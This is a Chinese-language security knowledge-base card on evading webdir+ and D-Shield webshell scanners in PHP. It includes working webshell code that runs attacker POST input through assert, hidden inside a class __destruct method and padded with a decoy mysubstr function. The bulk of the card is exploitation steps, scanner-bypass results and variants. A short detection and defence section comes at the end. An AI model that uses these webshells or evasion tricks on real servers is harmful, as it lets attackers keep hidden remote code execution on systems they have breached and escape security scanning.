---
id: web-php-rce-webshell-function-rewrite-junk-noise-dshield-evasion
title: PHP WebShell 免杀：重写内置函数绕 webdir+ 函数名规则，再用类魔术方法与无关函数噪声骗过 D盾
type: scenario
domain: web
path: web/php/rce
technique: webshell-function-rewrite-junk-noise-dshield-evasion
tags:
- php
- webshell
- evasion
- dshield
- webdir
- regex-scanner
- magic-method
- junk-code
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V934
  verified_at: '2026-11-17T23:09:13+08:00'
  notes: 已对照原文及 15 图核对：基线 webdir+ 1/1(图10)、mysubstr 版 0/1(图11)、D盾 2 级变量函数(图12)、__destruct+噪声函数 0 检出(图13/15)、仅 __destruct 无噪声 5 级已知后门(图14)全部与卡片一致；mysubstr/__destruct/无关函数 PoC 与原文一致。修正：原文未写 D盾 版本（删去虚构的 2.1.6.2，改为版本未标注）及一处括号笔误。与既有 nested-block-magical-method 卡仅 related（该卡讲多层嵌套/诱饵块，本卡讲重写内置函数+无关函数噪声），非同链；dup-scan 无相关 pair。非组件类，未设 versions。
url: /docs/web/php/rce/web-php-rce-webshell-function-rewrite-junk-noise-dshield-evasion/
draft: false
kb_aliases:
- 重写 substr 免杀
- mysubstr webshell
- 无关函数免杀
- D盾 噪声绕过
- 魔术方法藏 assert
- webdir 绕过
---

## 一句话结论

`substr("assertxx",0,6)` 这类用内置函数切割危险函数名的写法会被 webdir+ 按函数名规则检出；把 `substr` 重写成自实现的 `mysubstr` 循环后即可通过 webdir+（0/1），因为文件里不再出现被规则匹配的 `substr` 调用形态。D盾 仍能按语法/行为报「变量函数」2 级；把 `assert` 移进类的 `__destruct` 魔术方法即可 0 检出。更关键的是 D盾 判定会被无关代码扰动：去掉那个运行时用不到的 `mysubstr` 函数就报「已知后门」5 级，任保留一个无关函数（哪怕只是重复 echo 字符串）又能回到 0 检出——保留噪声函数是稳定骗过其特征判定的实用技巧。

## 原理

- **正则查杀按“函数名 + 危险词”匹配**：webdir+ 的规则覆盖了 `substr` 切割 `assert` 的组合；把 `substr` 替换为语义等价的自定义函数 `mysubstr`（逐字符循环截取）后，源码里不再有匹配规则的内置函数名，扫描 0 检出，但运行时 `$c = mysubstr('assert(xyz@',0,6)` 仍得到 `assert` 并可执行。
- **沙盒/语法查杀看行为或调用形态**：D盾 对该文件报 2 级「(内藏)(可疑)变量函数」，说明它不只看字面词，还能从 `$c($_POST['zero'])` 的变量函数调用推断风险；仅重写函数名无法绕过。
- **魔术方法再加一层壳**：把 sink 放进 `class pure{ function __destruct(){ assert("$this->a"); } }`，并在对象属性中赋 `$_POST` 值，触发点在析构期、调用形态不再是“请求参数直接当函数名”，D盾 0 检出。
- **无关代码扰动特征**：原文实测，同一 `__destruct` 结构保留 `mysubstr` 函数时 0 检出；删掉 `mysubstr` 后 D盾 报「已知后门」5 级；换成任意一个无关函数（如只重复 echo 字符串的 `mysubstr`）又回到 0 检出。说明 D盾 的判定对文件中与本马执行无关的函数/代码敏感，添加无害噪声代码可以改变其特征抽取结果（与现有“诱饵 try/catch”技巧同源）。
- **为什么可行**：所有改动都是合法 PHP，运行时语义不变；绕过的是查杀工具的规则/特征稳定性，而不是 PHP 本身的安全机制。

## 触发条件

- 目标为 PHP 5.x/7.x（`assert` 字符串求值需 `zend.assertions=1`；PHP 8 起需换 `eval`/`system` 等 sink）。
- webshell 文件可落地并可被 PHP 解析（上传、写入、包含）。
- 查杀工具为 webdir+（正则函数名规则）与 D盾（语法/行为启发）这类静态扫描；原文测试所用 D盾 版本未标注（文章发布于 2021-03）。
- 攻击者能控制 POST 参数传入待执行代码。

## 利用步骤

1. 基线：`$a = substr("assertxx",0,6); $a($_POST['x']);` 投放 webdir+，确认被检出。
2. 重写：用自实现的 `mysubstr` 替换 `substr`，`$c = mysubstr('assert(xyz@', 0, 6); $c($_POST['zero']);`，webdir+ 复测应 0 检出。
3. 用 D盾 复测，预期报 2 级变量函数；把 sink 改为 `class pure{ public $a=''; function __destruct(){ assert("$this->a"); } }` 并 `$b->a = $_POST['zero'];`，D盾 复测应 0 检出。
4. 稳定性处理：保留一段与执行无关的函数/代码（原文用不会被调用的 `mysubstr` 或任意 echo 函数），再次复测确认 D盾 维持 0 检出；若删掉噪声代码可能重新被报「已知后门」。
5. 用蚁剑/手工 POST 验证运行时可执行（PHP 7.x + `zend.assertions=1`）。

## PoC

被 webdir+ 检出的基线：

```php
<?php
$a = substr("assertxx", 0, 6);
$a($_POST['x']);
```

重写 substr + 类 __destruct + 无关函数噪声（可过 webdir+ 与 D盾）：

```php
<?php
class pure
{
    public $a = '';
    function __destruct(){
        assert("$this->a");
    }
}
$b = new pure;
$b->a = $_POST['zero'];

function mysubstr($string, $start = 0, $length = null) {   // 本马运行时不调用，作噪声
    $result = '';
    $strLength = strlen($string);
    if ($length === null) { $length = $strLength; }
    $length = (int) $length;
    $start = $start < 0 ? ($strLength + $start) : $start;
    $end = $length < 0 ? ($strLength + $length) : $start + $length;
    if ($start > $strLength || ($end - $start) === 0) { return $result; }
    for (; $start < $end; $start ++) { $result .= $string[$start]; }
    return $result;
}
```

原文截图结果：基线 webdir+ 1/1（HEUR.WebShell.Chopper.A.1）；`mysubstr` 版 webdir+ 0/1；D盾 报 2 级「变量函数」；`__destruct` + `mysubstr` 版与「`__destruct` + 任意无关函数」版 D盾 0 可疑；仅 `__destruct` 无噪声函数时 D盾 5 级「已知后门」。未给出目标 PHP 版本。

## 变体与关联

- 变体：重写的对象可以换成任何被规则收录的内置函数（`str_replace`、`preg_match` 等）；无关噪声可以是任意函数、注释块或诱饵 try/catch，只要改变扫描器的特征输入。
- 关联：`[[web-php-rce-webshell-nested-block-magical-method-dshield-evasion]]`（类/魔术方法/诱饵块多层嵌套使 D盾 漏报，本卡在其基础上补充“重写内置函数”与“无关函数噪声”两个观察）、`[[web-php-rce-webshell-eval-assert-argument-padding-substr-evasion]]`（substr 恒等变换中断数据流推断）、`[[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]`（函数名分片重建）。
- 边界：结论依赖当时 D盾 的具体规则与特征实现，换版本/扫描器可能失效；对本马做真实沙盒执行或 RASP 动态监控仍可发现；PHP 8 下 assert 字符串模式不可用。

## 检测与防御

- 检测：对“变量函数调用 + 请求参数”做跨语句数据流分析；识别自定义函数模拟内置函数（循环截取/拼接）与析构期 sink；沙盒实际执行并 hook assert/eval/变量函数。
- 分析侧：看到 `mysubstr`/`__destruct` 组合应直接按行为审计，不依赖扫描器级别结论——原文表明同一文件加/删无关函数可在 0 与 5 级之间跳变。
- 防御：上传目录禁止 PHP 解析、Web 目录只读；`disable_functions` 禁用 assert/eval；部署 RASP；扫描结果需结合人工复核与动态验证。
